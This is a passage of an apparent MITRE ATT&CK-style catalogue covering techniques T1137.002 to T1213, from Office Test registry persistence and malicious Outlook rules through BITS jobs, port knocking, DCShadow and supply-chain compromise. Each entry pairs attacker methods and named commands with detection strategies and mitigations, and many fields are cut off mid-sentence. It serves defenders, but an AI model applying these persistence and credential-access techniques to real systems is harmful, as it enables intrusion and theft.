Adversaries may abuse the Microsoft Office "Office Test" Registry key to obtain persistence on a compromised system. An Office Test Registry location exists that allows a user to specify an arbitrary DLL that will be executed every time an Office application is started. This Registry key is thought to be used by Microsoft to load DLLs for testing and debugging purposes while developing Office applications. This Registry key is not created by default during an Office installation. There exist user and global Registry keys for the Office Test feature, such as: * `HKEY_CURRENT_USER\Software\Microsoft\Office test\Special\Perf` * `HKEY_LOCAL_MACHINE\Software\Microsoft\Office test\Special\Perf` Ad
Detection: Detect Persistence via Office Test Registry DLL Injection - Adversaries create the 'Office Test\Special\Perf' registry key and specify a malicious DLL path that is auto-loaded when an Office application starts. This DLL is injected into the Office process memory space and can provide persistent exec
Mitigations: Software Configuration; Behavior Prevention on Endpoint
Used by: APT28

### T1137.003 Outlook Forms
Tactics: persistence. Platforms: Windows, Office Suite.
Adversaries may abuse Microsoft Outlook forms to obtain persistence on a compromised system. Outlook forms are used as templates for presentation and functionality in Outlook messages. Custom Outlook forms can be created that will execute code when a specifically crafted email is sent by an adversary utilizing the same custom Outlook form. Once malicious forms have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious forms will execute when an adversary sends a specifically crafted email to the user.
Detection: Detect Persistence via Outlook Custom Forms Triggered by Malicious Email - Adversary uses a tool like Ruler to insert a malicious custom form into the user's Outlook mailbox. The form is designed to auto-execute on Outlook startup or on receipt of a specially crafted email. This results in child processes launched
Mitigations: Update Software; Behavior Prevention on Endpoint

### T1137.004 Outlook Home Page
Tactics: persistence. Platforms: Windows, Office Suite.
Adversaries may abuse Microsoft Outlook's Home Page feature to obtain persistence on a compromised system. Outlook Home Page is a legacy feature used to customize the presentation of Outlook folders. This feature allows for an internal or external URL to be loaded and presented whenever a folder is opened. A malicious HTML page can be crafted that will execute code when loaded by Outlook Home Page. Once malicious home pages have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious Home Pages will execute when the right Outlook folder is loaded/reloaded.
Detection: Detect Persistence via Outlook Home Page Exploitation - Adversary uses a tool like Ruler to configure a malicious Outlook folder Home Page that loads a remote or embedded HTML payload upon folder interaction. Execution chain begins with Outlook launching, a specific folder being accessed, and a 
Mitigations: Update Software; Behavior Prevention on Endpoint
Used by: OilRig

### T1137.005 Outlook Rules
Tactics: persistence. Platforms: Windows, Office Suite.
Adversaries may abuse Microsoft Outlook rules to obtain persistence on a compromised system. Outlook rules allow a user to define automated behavior to manage email messages. A benign rule might, for example, automatically move an email to a particular folder in Outlook if it contains specific words from a specific sender. Malicious Outlook rules can be created that can trigger code execution when an adversary sends a specifically crafted email to that user. Once malicious rules have been added to the user’s mailbox, they will be loaded when Outlook is started. Malicious rules will execute when an adversary sends a specifically crafted email to the user.
Detection: Detect Persistence via Malicious Outlook Rules - Adversary uses a tool like Ruler or MFCMapi to create a malicious Outlook rule that triggers execution upon receipt of a crafted email. On email delivery, Outlook executes the rule, resulting in code execution (e.g., launching mshta.exe or 
Mitigations: Update Software; Behavior Prevention on Endpoint

### T1137.006 Add-ins
Tactics: persistence. Platforms: Windows, Office Suite.
Adversaries may abuse Microsoft Office add-ins to obtain persistence on a compromised system. Office add-ins can be used to add functionality to Office programs. There are different types of add-ins that can be used by the various Office products; including Word/Excel add-in Libraries (WLL/XLL), VBA add-ins, Office Component Object Model (COM) add-ins, automation add-ins, VBA Editor (VBE), Visual Studio Tools for Office (VSTO) add-ins, and Outlook add-ins. Add-ins can be used to obtain persistence because they can be set to execute code when an Office application starts.
Detection: Detect Persistence via Malicious Office Add-ins - An adversary writes or drops a malicious Office Add-in (e.g., WLL, XLL, COM) to a trusted directory or modifies registry keys to load malicious add-ins on Office application launch. Upon user opening Word or Excel, the add-in is automatical
Mitigations: Behavior Prevention on Endpoint
Used by: Naikon

### T1140 Deobfuscate/Decode Files or Information
Tactics: stealth. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use Obfuscated Files or Information to hide artifacts of an intrusion from analysis. They may require separate mechanisms to decode or deobfuscate that information depending on how they intend to use it. Methods for doing that include built-in functionality of malware or by using utilities present on the system. One such example is the use of certutil to decode a remote access tool portable executable file that has been hidden inside a certificate file. Another example is using the Windows `copy /b` or `type` command to reassemble binary fragments into a malicious payload. Sometimes a user's action may be required to open it for deobfuscation or decryption as part of User Exe
Detection: Detect Adversary Deobfuscation or Decoding of Files and Payloads - An adversary leverages built-in tools such as certutil.exe, powershell.exe, or copy.exe to decode, reassemble, or extract hidden malicious content from obfuscated containers or encoded formats. The decoding utility often spawns shortly afte
Used by: APT19, APT28, APT38, APT39, Agrius, BRONZE BUTLER

### T1176 Software Extensions
Tactics: persistence. Platforms: Linux, macOS, Windows.
Adversaries may abuse software extensions to establish persistent access to victim systems. Software extensions are modular components that enhance or customize the functionality of software applications, including web browsers, Integrated Development Environments (IDEs), and other platforms. Extensions are typically installed via official marketplaces, app stores, or manually loaded by users, and they often inherit the permissions and access levels of the host application. Malicious extensions can be introduced through various methods, including social engineering, compromised marketplaces, or direct installation by users or by adversaries who have already gained access to a system. Malicio
Detection: Detection of Malicious or Unauthorized Software Extensions - Installation or execution of a malicious browser or IDE extension, followed by abnormal registry entries or outbound network connections from the host application
Mitigations: Limit Software Installation; Audit; User Training; Update Software; Execution Prevention

### T1176.001 Browser Extensions
Tactics: persistence. Platforms: Linux, Windows, macOS.
Adversaries may abuse internet browser extensions to establish persistent access to victim systems. Browser extensions or plugins are small programs that can add functionality to and customize aspects of internet browsers. They can be installed directly via a local file or custom URL or through a browser's app store - an official online platform where users can browse, install, and manage extensions for a specific web browser. Extensions generally inherit the web browser's permissions previously granted. Malicious extensions can be installed into a browser through malicious app store downloads masquerading as legitimate extensions, through social engineering, or by an adversary that has alre
Detection: Detecting Malicious Browser Extensions Across Platforms - Installation of a new browser extension followed by suspicious file writes or outbound network connections to untrusted domains by the browser process.
Mitigations: Limit Software Installation; Audit; Update Software; User Training; Execution Prevention
Used by: Kimsuky

### T1176.002 IDE Extensions
Tactics: persistence. Platforms: Linux, macOS, Windows.
Adversaries may abuse an integrated development environment (IDE) extension to establish persistent access to victim systems. IDEs such as Visual Studio Code, IntelliJ IDEA, and Eclipse support extensions - software components that add features like code linting, auto-completion, task automation, or integration with tools like Git and Docker. A malicious extension can be installed through an extension marketplace (i.e., Compromise Software Dependencies and Development Tools) or side-loaded directly into the IDE. In addition to installing malicious extensions, adversaries may also leverage benign ones. For example, adversaries may establish persistent SSH tunnels via the use of the VSCode Rem
Detection: Detect malicious IDE extension install/usage and IDE tunneling - Adversary installs or side-loads an IDE extension (VS Code, IntelliJ/JetBrains, Eclipse) or enables IDE tunneling. Chain: (1) IDE binary starts on a non-developer endpoint or server, often with install/force/tunnel flags → (2) extension fil
Mitigations: Execution Prevention; Update Software; Audit; Limit Software Installation; User Training
Used by: Mustang Panda, TeamPCP

### T1185 Browser Session Hijacking
Tactics: collection. Platforms: Windows.
Adversaries may take advantage of security vulnerabilities and inherent functionality in browser software to change content, modify user-behaviors, and intercept information as part of various browser session hijacking techniques. A specific example is when an adversary injects software into a browser that allows them to inherit cookies, HTTP sessions, and SSL client certificates of a user then use the browser as a way to pivot into an authenticated intranet. Executing browser-based behaviors such as pivoting may require specific process permissions, such as `SeDebugPrivilege` and/or high-integrity/administrator rights. Another example involves pivoting browser traffic from the adversary's b
Detection: Detect browser session hijacking via privilege, handle access, and remote thread into browsers - Adversary gains high integrity or special privileges (e.g., SeDebugPrivilege), locates a running browser process, opens it with write/inject rights, and modifies it (e.g., CreateRemoteThread / DLL load) to inherit cookies/tokens or establis
Mitigations: User Training; User Account Management
Used by: Kimsuky

### T1187 Forced Authentication
Tactics: credential-access. Platforms: Windows.
Adversaries may gather credential material by invoking or forcing a user to automatically provide authentication information through a mechanism in which they can intercept that information. The Server Message Block (SMB) protocol is commonly used in Windows networks for authentication and communication between systems for access to resources and file sharing. When a Windows system attempts to connect to an SMB resource it will automatically attempt to authenticate and send credential information for the current user to the remote system. This behavior is typical in enterprise environments so that users do not need to enter credentials to access network resources. Web Distributed Authoring a
Detection: Detect Forced SMB/WebDAV Authentication via lure files and outbound NTLM - Adversary stages a lure that references a remote resource (e.g., LNK/SCF/Office template). When the user opens/renders the file or a shell enumerates icons, the host automatically attempts SMB or WebDAV authentication to the attacker host. 
Mitigations: Password Policies; Filter Network Traffic
Used by: DarkHydrus, Dragonfly

### T1189 Drive-by Compromise
Tactics: initial-access. Platforms: Identity Provider, Linux, macOS, Windows.
Adversaries may gain access to a system through a user visiting a website over the normal course of browsing. Multiple ways of delivering exploit code to a browser exist (i.e., Drive-by Target), including: * A legitimate website is compromised, allowing adversaries to inject malicious code * Script files served to a legitimate website from a publicly writeable cloud storage bucket are modified by an adversary * Malicious ads are paid for and served through legitimate ad providers (i.e., Malvertising) * Built-in web application interfaces that allow user-controllable content are leveraged for the insertion of malicious scripts or iFrames (e.g., cross-site scripting) Browser push notifications
Detection: Drive-by Compromise — Behavior-based, Multi-platform Detection Strategy (T1189) - Correlated evidence of anomalous browser/network behavior (suspicious external resource fetches and script injection patterns) followed by atypical child processes, ephemeral execution contexts, memory modification or process injection, and
Mitigations: Exploit Protection; Update Software; Application Isolation and Sandboxing; Restrict Web-Based Content; User Training
Used by: APT19, APT28, APT32, APT37, APT38, Andariel

### T1190 Exploit Public-Facing Application
Tactics: initial-access. Platforms: Containers, ESXi, IaaS, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to exploit a weakness in an Internet-facing host or system to initially access a network. The weakness in the system can be a software bug, a temporary glitch, or a misconfiguration. Exploited applications are often websites/web servers, but can also include databases (like SQL), standard services (like SMB or SSH), network device administration and management protocols (like SNMP and Smart Install), and any other system with Internet-accessible open sockets. On ESXi infrastructure, adversaries may exploit exposed OpenSLP services; they may alternatively exploit exposed VMware vCenter servers. Depending on the flaw being exploited, this may also involve Exploitation f
Detection: Exploit Public-Facing Application – multi-signal correlation (request → error → post-exploit process/egress) - Adversary sends crafted HTTP/S (or other service) input to an Internet-facing app (IIS/ASP.NET, API, device portal). Chain: (1) abnormal request patterns to public endpoint → (2) elevated 4xx/5xx or unusual methods/paths → (3) server proces
Mitigations: Application Isolation and Sandboxing; Filter Network Traffic; Network Segmentation; Vulnerability Scanning; Privileged Account Management
Used by: APT28, APT29, APT39, APT41, APT5, Agrius

### T1195 Supply Chain Compromise
Tactics: initial-access. Platforms: Linux, Windows, macOS, SaaS.
Adversaries may manipulate products or product delivery mechanisms prior to receipt by a final consumer for the purpose of data or system compromise. Supply chain compromise can take place at any stage of the supply chain including: * Manipulation of development tools * Manipulation of a development environment * Manipulation of source code repositories (public or private) * Manipulation of source code in open-source dependencies * Manipulation of software update/distribution mechanisms * Compromised/infected system images (removable media infected at the factory) * Replacement of legitimate software with modified versions * Sales of modified/counterfeit products to legitimate distributors *
Detection: Behavioral detection for Supply Chain Compromise (package/update tamper → install → first-run) - 1) New or updated software is delivered/installed from atypical sources or with signature/hash mismatches; 2) installer/updater writes binaries to unexpected paths or replaces existing signed files; 3) first run causes unsigned/abnormally s
Mitigations: Boot Integrity; Application Developer Guidance; Update Software; User Account Management; Vulnerability Scanning
Used by: Ember Bear, OilRig, Sandworm Team

### T1195.001 Compromise Software Dependencies and Development Tools
Tactics: initial-access. Platforms: Linux, macOS, Windows.
Adversaries may manipulate software dependencies and development tools prior to receipt by a final consumer for the purpose of data or system compromise. Applications often depend on external software to function properly. Popular open source projects that are used as dependencies in many applications, such as pip and NPM packages, may be targeted as a means to add malicious code to users of the dependency. This may also include abandoned packages, which in some cases could be re-registered by threat actors after being removed by the original owner. Adversaries may also employ "typosquatting" or name-confusion by choosing names similar to existing popular libraries or packages in order to de
Detection: Supply-chain tamper in dependencies/dev-tools (manager→write/install→first-run→egress) - Adversary manipulates dependencies/dev tools used by developers or CI: a package manager (npm/yarn/pnpm, pip/pipenv, nuget/dotnet, chocolatey/winget, maven/gradle) or a compiler/IDE downloads or restores content; files are written under pro
Mitigations: Limit Software Installation; Vulnerability Scanning; Update Software; Application Developer Guidance
Used by: APT38, ShinyHunters, TeamPCP

### T1195.002 Compromise Software Supply Chain
Tactics: initial-access. Platforms: Linux, Windows, macOS.
Adversaries may manipulate application software prior to receipt by a final consumer for the purpose of data or system compromise. Supply chain compromise of software can take place in a number of ways, including manipulation of the application source code, manipulation of the update/distribution mechanism for that software, or replacing compiled releases with a modified version. Targeting may be specific to a desired victim set or may be distributed to a broad set of consumers but only move on to additional tactics on specific victims.
Detection: Compromised software/update chain (installer/write → first-run/child → egress/signature anomaly) - Adversary ships a tampered application or update: an updater/installer (msiexec/setup/update.exe/vendor service) writes or replaces binaries; on first run it spawns scripts/shells or unsigned DLLs and beacons to non-approved update CDNs/hos
Mitigations: Update Software; Vulnerability Scanning
Used by: APT41, Cobalt Group, Daggerfly, Dragonfly, FIN7, GOLD SOUTHFIELD

### T1195.003 Compromise Hardware Supply Chain
Tactics: initial-access. Platforms: Linux, macOS, Windows.
Adversaries may manipulate hardware components in products prior to receipt by a final consumer for the purpose of data or system compromise. By modifying hardware or firmware in the supply chain, adversaries can insert a backdoor into consumer networks that may be difficult to detect and give the adversary a high degree of control over the system. Hardware backdoors may be inserted into various devices, such as servers, workstations, network infrastructure, or peripherals.
Detection: Hardware Supply Chain Compromise Detection via Host Status & Boot Integrity Checks - Detects tampered hardware or firmware via anomalous host status telemetry. Behavioral chain: (1) Pre-OS or firmware components exhibit unexpected version changes, signature failures, or modified boot paths; (2) System management/firmware to
Mitigations: Boot Integrity

### T1197 BITS Jobs
Tactics: stealth, persistence, execution. Platforms: Windows.
Adversaries may abuse BITS jobs to persistently execute code and perform various background tasks. Windows Background Intelligent Transfer Service (BITS) is a low-bandwidth, asynchronous file transfer mechanism exposed through Component Object Model (COM). BITS is commonly used by updaters, messengers, and other applications preferred to operate in the background (using available idle bandwidth) without interrupting other networked applications. File transfer tasks are implemented as BITS jobs, which contain a queue of one or more file operations. The interface to create and manage BITS jobs is accessible through PowerShell and the BITSAdmin tool. Adversaries may abuse BITS to download (e.g.
Detection: Detect abuse of Windows BITS Jobs for download, execution and persistence - Behavioral chain: (1) An actor creates or modifies a BITS job via bitsadmin.exe, PowerShell BITS cmdlets, or COM; (2) the job performs HTTP(S)/SMB network transfers while the owning user is logged on; (3) upon job completion/error, BITS lau
Mitigations: User Account Management; Filter Network Traffic; Operating System Configuration
Used by: APT39, APT41, Leviathan, Patchwork, Wizard Spider

### T1199 Trusted Relationship
Tactics: initial-access. Platforms: IaaS, Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may breach or otherwise leverage organizations who have access to intended victims. Access through trusted third party relationship abuses an existing connection that may not be protected or receives less scrutiny than standard mechanisms of gaining access to a network. Organizations often grant elevated access to second or third-party external providers in order to allow them to manage internal systems as well as cloud-based environments. Some examples of these relationships include IT services contractors, managed security providers, infrastructure contractors (e.g. HVAC, elevators, physical security). The third-party provider's access may be intended to be limited to the infra
Detection: Detect abuse of Trusted Relationships (third-party and delegated admin access) - Behavioral chain: (1) a login from a third-party account or untrusted source network establishes an interactive/remote session; (2) the session acquires elevated privileges or accesses sensitive resources atypical for that account; (3) subs
Mitigations: Multi-factor Authentication; User Account Management; Network Segmentation
Used by: APT28, APT29, GOLD SOUTHFIELD, HAFNIUM, LAPSUS$, NIMBUS MANTICORE

### T1200 Hardware Additions
Tactics: initial-access. Platforms: Windows, Linux, macOS.
Adversaries may physically introduce computer accessories, networking hardware, or other computing devices into a system or network that can be used as a vector to gain access. Rather than just connecting and distributing payloads via removable storage (i.e. Replication Through Removable Media), more robust hardware additions can be used to introduce new functionalities and/or features into a system that can then be abused. While public references of usage by threat actors are scarce, many red teams/penetration testers leverage hardware additions for initial access. Commercial and open source products can be leveraged with capabilities such as passive network tapping, network traffic modific
Detection: Detect unauthorized or suspicious Hardware Additions (USB/Thunderbolt/Network) - Chain: (1) a new external device is recognized by Windows (USB/Thunderbolt/PCIe) or a new block device appears; (2) within a short window, the same user/session spawns processes or the OS mounts a new volume; (3) optional follow-on activity
Mitigations: Limit Access to Resource Over Network; Limit Hardware Installation
Used by: DarkVishnya

### T1201 Password Policy Discovery
Tactics: discovery. Platforms: Windows, Linux, macOS, IaaS, Network Devices, Identity Provider, SaaS, Office Suite.
Adversaries may attempt to access detailed information about the password policy used within an enterprise network or cloud environment. Password policies are a way to enforce complex passwords that are difficult to guess or crack through Brute Force. This information may help the adversary to create a list of common passwords and launch dictionary and/or brute force attacks which adhere to the policy (e.g. if the minimum password length should be 8, then not trying passwords such as 'pass123'; not checking for more than 3-4 passwords per account if the lockout is set to 6 as to not lock out accounts). Password policies can be set and discovered on Windows, Linux, and macOS systems via vario
Detection: Password Policy Discovery – cross-platform behavior-chain analytics - Cause→effect chain: (1) a user or service spawns a shell/PowerShell that queries local/domain password policy via commands/cmdlets (e.g., `net accounts`, `Get-ADDefaultDomainPasswordPolicy`, `secedit /export`); (2) optional directory/LDAP r
Mitigations: Password Policies
Used by: Chimera, OilRig, Turla

### T1202 Indirect Command Execution
Tactics: stealth. Platforms: Windows.
Adversaries may abuse utilities that allow for command execution to bypass security restrictions that limit the use of command-line interpreters. Various Windows utilities may be used to execute commands, possibly without invoking cmd. For example, Forfiles, the Program Compatibility Assistant (`pcalua.exe`), components of the Windows Subsystem for Linux (WSL), `Scriptrunner.exe`, as well as other utilities may invoke the execution of programs and commands from a Command and Scripting Interpreter, Run window, or via scripts. Adversaries may also abuse the `ssh.exe` binary to execute malicious commands via the `ProxyCommand` and `LocalCommand` options, which can be invoked via the `-o` flag o
Detection: Indirect Command Execution – Windows utility abuse behavior chain - Cause→effect chain: (1) A user or service launches an indirection utility (e.g., forfiles.exe, pcalua.exe, wsl.exe, scriptrunner.exe, ssh.exe with -o ProxyCommand/LocalCommand). (2) That utility spawns a secondary program/command (PowerShel
Used by: Lazarus Group, RedCurl

### T1203 Exploitation for Client Execution
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may exploit software vulnerabilities in client applications to execute code. Vulnerabilities can exist in software due to unsecure coding practices that can lead to unanticipated behavior. Adversaries can take advantage of certain vulnerabilities through targeted exploitation for the purpose of arbitrary code execution. Oftentimes the most valuable exploits to an offensive toolkit are those that can be used to obtain code execution on a remote system because they can be used to gain access to that system. Users will expect to see files related to the applications they commonly used to do work, so they are a useful target for exploit research and development because of their high 
Detection: Exploitation for Client Execution – cross-platform behavior chain (browser/Office/3rd-party apps) - Cause→effect chain: (1) A client app (browser, Office, PDF/Flash/reader) experiences a crash/abnormal exit or loads from an unusual location, then (2) drops or modifies a file in user-writable paths, and/or (3) spawns an unexpected child (e
Mitigations: Exploit Protection; Update Software; Application Isolation and Sandboxing
Used by: APT12, APT28, APT29, APT3, APT32, APT33

### T1204 User Execution
Tactics: execution. Platforms: Linux, Windows, macOS, IaaS, Containers.
An adversary may rely upon specific actions by a user in order to gain execution. Users may be subjected to social engineering to get them to execute malicious code by, for example, opening a malicious document file or link. These user actions will typically be observed as follow-on behavior from forms of Phishing. While User Execution frequently occurs shortly after Initial Access it may occur at other phases of an intrusion, such as when an adversary places a file in a shared directory or on a user's desktop hoping that a user will click on it. This activity may also be seen shortly after Internal Spearphishing. Adversaries may also deceive users into performing actions such as: * Enabling
Detection: User Execution – multi-surface behavior chain (documents/links → helper/unpacker → LOLBIN/child → egress) - Cause→effect chain: (1) User-facing app (Office/PDF/archiver/browser) records an open/click or abnormal event, then (2) a downloaded file is created in a user-writable path and/or decompressed, (3) the parent user app spawns a living-off-th
Mitigations: User Training; Execution Prevention; Behavior Prevention on Endpoint; Restrict Web-Based Content; Network Intrusion Prevention
Used by: LAPSUS$, Scattered Spider

### T1204.001 Malicious Link
Tactics: execution. Platforms: Linux, macOS, Windows.
An adversary may rely upon a user clicking a malicious link in order to gain execution. Users may be subjected to social engineering to get them to click on a link that will lead to code execution. This user action will typically be observed as follow-on behavior from Spearphishing Link. Clicking on a link may also lead to other execution techniques such as exploitation of a browser or application vulnerability via Exploitation for Client Execution. Links may also lead users to download files that require execution via Malicious File.
Detection: User Execution – Malicious Link (click → suspicious egress → download/write → follow-on activity) - Behavioral chain: (1) a user-facing app (browser/Office/email client) launches a URL or handles a link, then (2) the same process lineage makes an outbound connection to an untrusted domain/IP, (3) a file is downloaded or unpacked to a user
Mitigations: Network Intrusion Prevention; User Training; Restrict Web-Based Content
Used by: APT-C-36, APT28, APT29, APT3, APT32, APT33

### T1204.002 Malicious File
Tactics: execution. Platforms: Linux, macOS, Windows.
An adversary may rely upon a user opening a malicious file in order to gain execution. Users may be subjected to social engineering to get them to open a file that will lead to code execution. This user action will typically be observed as follow-on behavior from Spearphishing Attachment. Adversaries may use several types of files that require a user to execute them, including .doc, .pdf, .xls, .rtf, .scr, .exe, .lnk, .pif, .cpl, .reg, and .iso. Adversaries may employ various forms of Masquerading and Obfuscated Files or Information to increase the likelihood that a user will open and successfully execute a malicious file. These methods may include using a familiar naming convention and/or p
Detection: User Execution – Malicious File via download/open → spawn chain (T1204.002) - User opens a file delivered by email, web, chat, or share. The handler application (Word/PDF reader/archiver) creates a file in user-controlled paths (Downloads, Temp, Desktop) and then spawns a new or unusual child process (e.g., powershel
Mitigations: Execution Prevention; Behavior Prevention on Endpoint; User Training
Used by: APT-C-36, APT12, APT19, APT28, APT29, APT30

### T1204.003 Malicious Image
Tactics: execution. Platforms: IaaS, Containers.
Adversaries may rely on a user running a malicious image to facilitate execution. Amazon Web Services (AWS) Amazon Machine Images (AMIs), Google Cloud Platform (GCP) Images, and Azure Images as well as popular container runtimes such as Docker can be backdoored. Backdoored images may be uploaded to a public repository via Upload Malware, and users may then download and deploy an instance or container from the image without realizing the image is malicious, thus bypassing techniques that specifically achieve Initial Access. This can lead to the execution of malicious code, such as code that executes cryptocurrency mining, in the instance or container. Adversaries may also name images a certai
Detection: User Execution – Malicious Image (containers & IaaS) – pull/run → start → anomalous behavior (T1204.003) - CONTAINERS (Docker/K8s/containerd): A user pulls an untrusted image from a public/unknown registry and then creates/starts a container from that image. Shortly after start, the container spawns unexpected utilities (e.g., curl/wget/bash/pyt
Mitigations: Code Signing; Network Intrusion Prevention; User Training; Audit
Used by: TeamTNT

### T1204.004 Malicious Copy and Paste
Tactics: execution. Platforms: Linux, macOS, Windows.
An adversary may rely upon a user copying and pasting code in order to gain execution. Users may be subjected to social engineering to get them to copy and paste code directly into a Command and Scripting Interpreter. One such strategy is "ClickFix," in which adversaries present users with seemingly helpful solutions—such as prompts to fix errors or complete CAPTCHAs—that instead instruct the user to copy and paste malicious code. Malicious websites, such as those used in Drive-by Compromise, may present fake error messages or CAPTCHA prompts that instruct users to open a terminal or the Windows Run Dialog box and execute an arbitrary command. These commands may be obfuscated using encoding 
Detection: User Execution – Malicious Copy & Paste (browser/email → shell with obfuscated one-liner) – T1204.004 - A user is socially engineered (web page, email, document) to open Run/PowerShell/CMD and paste an obfuscated one-liner. The chain is: (1) user context active in a browser/email/office app → (2) process creation of a command interpreter with
Mitigations: Execution Prevention; Network Intrusion Prevention; Restrict Web-Based Content
Used by: Contagious Interview, Kimsuky, MuddyWater

### T1204.005 Malicious Library
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may rely on a user installing a malicious library to facilitate execution. Threat actors may Upload Malware to package managers such as NPM and PyPi, as well as to public code repositories such as GitHub. Users may install libraries without realizing they are malicious, thus bypassing techniques that specifically achieve Initial Access. This can lead to the execution of malicious code, such as code that establishes persistence, steals data, or mines cryptocurrency. In some cases, threat actors may compromise and backdoor existing popular libraries (i.e., Compromise Software Dependencies and Development Tools). Alternatively, they may create entirely new packages and leverage beha
Detection: User-Initiated Malicious Library Installation via Package Manager (T1204.005) - User-initiated installation of Python (pip), NodeJS (npm), or other language libraries, followed by unexpected network connections, credential access, or startup file modifications. Defender sees `pip install` or `npm install` commands run 
Mitigations: Limit Software Installation; Network Intrusion Prevention; User Training
Used by: Contagious Interview

### T1205 Traffic Signaling
Tactics: stealth, persistence, command-and-control. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may use traffic signaling to hide open ports or other malicious functionality used for persistence or command and control. Traffic signaling involves the use of a magic value or sequence that must be sent to a system to trigger a special response, such as opening a closed port or executing a malicious task. This may take the form of sending a series of packets with certain characteristics before a port will be opened that the adversary can use for command and control. Usually this series of packets consists of attempted connections to a predefined sequence of closed ports (i.e. Port Knocking), but can involve unusual flags, specific strings, or other unique characteristics. After
Detection: Traffic Signaling (Port-knock / magic-packet → firewall or service activation) – T1205 - A remote host sends a short sequence of failed connection attempts (RST/ICMP unreachable) to a set of closed ports. Within a brief window the endpoint (a) adds/enables a firewall rule or (b) a sniffer-backed process begins listening or open
Mitigations: Filter Network Traffic; Disable or Remove Feature or Program
Used by: Kimsuky, Mustang Panda, UNC3886

### T1205.001 Port Knocking
Tactics: stealth, persistence, command-and-control. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may use port knocking to hide open ports used for persistence or command and control. To enable a port, an adversary sends a series of attempted connections to a predefined sequence of closed ports. After the sequence is completed, opening a port is often accomplished by the host based firewall, but could also be implemented by custom software. This technique has been observed both for the dynamic opening of a listening port as well as the initiating of a connection to a listening server on a different system. The observation of the signal packets to trigger the communication can be conducted through different methods. One means, originally implemented by Cd00r, is to use the lib
Detection: Port-knock → rule/daemon change → first successful connect (T1205.001) - A remote source rapidly touches a short sequence of closed ports (SYN→RST/S0) on a Windows host. Within a short window the host changes firewall state (WFP rule added/modified or service starts listening) and then the same source completes 
Mitigations: Filter Network Traffic
Used by: PROMETHIUM, UNC3886

### T1205.002 Socket Filters
Tactics: stealth, persistence, command-and-control. Platforms: Linux, macOS, Windows.
Adversaries may attach filters to a network socket to monitor then activate backdoors used for persistence or command and control. With elevated permissions, adversaries can use features such as the `libpcap` library to open sockets and install filters to allow or disallow certain types of data to come through the socket. The filter may apply to all traffic passing through the specified network interface (or every interface if not specified). When the network interface receives a packet matching the filter criteria, additional actions can be triggered on the host, such as activation of a reverse shell. To establish a connection, an adversary sends a crafted packet to the targeted host that m
Detection: Socket-filter trigger → on-host raw-socket activity → reverse connection (T1205.002) - Adversary installs/uses packet-capture or raw-socket capability (WinPcap/Npcap, wpcap/packet DLLs or raw socket attach) and sets a filter. A crafted inbound packet is observed; within a short window the host process that loaded capture libr
Mitigations: Filter Network Traffic

### T1207 Rogue Domain Controller
Tactics: defense-impairment. Platforms: Windows.
Adversaries may register a rogue Domain Controller to enable manipulation of Active Directory data. DCShadow may be used to create a rogue Domain Controller (DC). DCShadow is a method of manipulating Active Directory (AD) data, including objects and schemas, by registering (or reusing an inactive registration) and simulating the behavior of a DC. Once registered, a rogue DC may be able to inject and replicate changes into AD infrastructure for any domain object, including credentials and keys. Registering a rogue DC involves creating a new server and nTDSDSA objects in the Configuration partition of the AD schema, which requires Administrator privileges (either Domain or local to the DC) or 
Detection: Detection Strategy for Rogue Domain Controller (DCShadow) Registration and Replication Abuse - Detection of rogue Domain Controller registration and Active Directory replication abuse by correlating: (1) creation/modification of nTDSDSA and server objects in the Configuration partition, (2) unexpected usage of Directory Replication S

### T1210 Exploitation of Remote Services
Tactics: lateral-movement. Platforms: Linux, Windows, macOS, ESXi.
Adversaries may exploit remote services to gain unauthorized access to internal systems once inside of a network. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code. A common goal for post-compromise exploitation of remote services is for lateral movement to enable access to a remote system. An adversary may need to determine if the remote system is in a vulnerable state, which may be done through Network Service Discovery or other Discovery methods looking for common, vulnerable software that may be deployed in the network
Detection: Exploitation of Remote Services – multi-platform lateral movement detection - Correlates inbound network access to remote service ports (e.g., SMB/RPC 445/135, RDP 3389, WinRM 5985/5986) with near-time instability in the target service (crash, abnormal restart), suspicious child process creation under the service, an
Mitigations: Disable or Remove Feature or Program; Vulnerability Scanning; Exploit Protection; Network Segmentation; Threat Intelligence Program
Used by: APT28, Dragonfly, Earth Lusca, Ember Bear, FIN7, Fox Kitten

### T1211 Exploitation for Stealth
Tactics: stealth. Platforms: Linux, Windows, macOS, SaaS, IaaS.
Adversaries may exploit vulnerabilities to evade detection by hiding activity, suppressing logging, or operating within trusted or unmonitored components. Adversaries may exploit a system or application vulnerability to avoid detection while maintaining access within an environment. Exploitation occurs when an adversary leverages a programming flaw to execute code in a manner that minimizes visibility or blends in with legitimate activity. Rather than directly disabling defenses, adversaries may use exploitation to circumvent monitoring and logging mechanisms. This can include abusing vulnerabilities in logging pipelines, security tools, or cloud infrastructure to evade audit trails, suppres
Detection: Detection Strategy for Exploitation for Stealth - Detects exploitation attempts targeting defensive security software or OS services. Defender observation includes abnormal process behavior (e.g., AV or EDR crashing unexpectedly), unsigned/untrusted modules loaded into defensive processes,
Mitigations: Exploit Protection; Update Software; Threat Intelligence Program; Application Isolation and Sandboxing
Used by: APT28, Velvet Ant

### T1212 Exploitation for Credential Access
Tactics: credential-access. Platforms: Linux, Windows, macOS, Identity Provider.
Adversaries may exploit software vulnerabilities in an attempt to collect credentials. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code. Credentialing and authentication mechanisms may be targeted for exploitation by adversaries as a means to gain access to useful credentials or circumvent the process to gain authenticated access to systems. One example of this is `MS14-068`, which targets Kerberos and can be used to forge Kerberos tickets using domain user permissions. Another example of this is replay attacks, in which 
Detection: Detection Strategy for Exploitation for Credential Access - Detects adversary exploitation of authentication mechanisms or credential validation processes. Defender perspective includes forged Kerberos tickets (e.g., MS14-068), abnormal LSASS memory access, replayed authentication attempts, and unex
Mitigations: Exploit Protection; Update Software; Application Developer Guidance; Threat Intelligence Program; Application Isolation and Sandboxing
Used by: UNC3886

### T1213 Data from Information Repositories
